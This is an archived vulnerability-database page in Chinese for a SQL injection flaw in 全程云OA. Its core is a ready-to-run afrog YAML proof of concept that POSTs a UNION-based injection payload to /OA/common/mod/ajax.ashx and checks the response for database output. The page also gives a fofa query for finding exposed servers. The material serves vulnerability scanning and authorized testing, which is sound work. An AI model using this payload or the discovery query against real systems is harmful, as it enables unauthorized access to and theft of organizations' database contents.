---
title: 'eqccd-oa-mod-ajax-sqli: 全程云OA SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 全程云OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eqccd-oa-mod-ajax-sqli.yaml
biupoc_url: https://poc.biu.life/ti/-wq3Yi_ocWzIvqf5XUBa65wZI5iX9ioI2Asyw6FDC532-rYU-H15stZOvzbG4nPRYiSL3yptlxa_BdDEB4UICN4kYOCGVEpjDLYoZJaL
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA__ajax.ashxSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.mhtsec.com/334/
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA-svc.asmxSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3413747.html
- https://blog.csdn.net/waxcj/article/details/135420362
- https://cn-sec.com/archives/2373418.html
- https://github.com/hackoadmin/POC2/blob/main/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA%E7%B3%BB%E7%BB%9FQCPES.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2370918.html
- https://github.com/Vme18000yuan/FreePOC
---

# eqccd-oa-mod-ajax-sqli: 全程云OA SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-wq3Yi_ocWzIvqf5XUBa65wZI5iX9ioI2Asyw6FDC532-rYU-H15stZOvzbG4nPRYiSL3yptlxa_BdDEB4UICN4kYOCGVEpjDLYoZJaL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：全程云OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

全程云OA中存在SQL注入漏洞fofa: "全程云OA" || "images/yipeoplehover.png"

## PoC

```yaml
id: eqccd-oa-mod-ajax-sqli

info:
  name: 全程云OA SQL注入漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    全程云OA中存在SQL注入漏洞
    fofa: "全程云OA" || "images/yipeoplehover.png"
  reference:
    - https://mp.weixin.qq.com/s/Gr-5nLv9tP_tkj_JR1Q-Mg
  tags: eqccd,sqli
  created: 2024/01/08

rules:
  r0:
    request:
      method: POST
      path: /OA/common/mod/ajax.ashx
      body: dll=DispartSell_Core.dll&class=DispartSell_Core.BaseData.DrpDataManager&method=GetProductById&id=1 UNION ALL SELECT 1,@@version,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28,29 -- A
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b'"PK_ID":') && 
      response.body.ibcontains(b'"sCode":') && 
      response.body.ibcontains(b'sql server')
expression: r0()
```

独立文件：[`pocs/2025/2025_eqccd-oa-mod-ajax-sqli-全程云oa-sql注入漏洞.yaml`](../../pocs/2025/2025_eqccd-oa-mod-ajax-sqli-全程云oa-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/eqccd-oa-mod-ajax-sqli.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA__ajax.ashxSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.mhtsec.com/334/
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA-svc.asmxSQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3413747.html
- https://blog.csdn.net/waxcj/article/details/135420362
- https://cn-sec.com/archives/2373418.html
- https://github.com/hackoadmin/POC2/blob/main/%E5%85%A8%E7%A8%8B%E4%BA%91OA/%E5%85%A8%E7%A8%8B%E4%BA%91OA%E7%B3%BB%E7%BB%9FQCPES.asmx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2370918.html
- https://github.com/Vme18000yuan/FreePOC
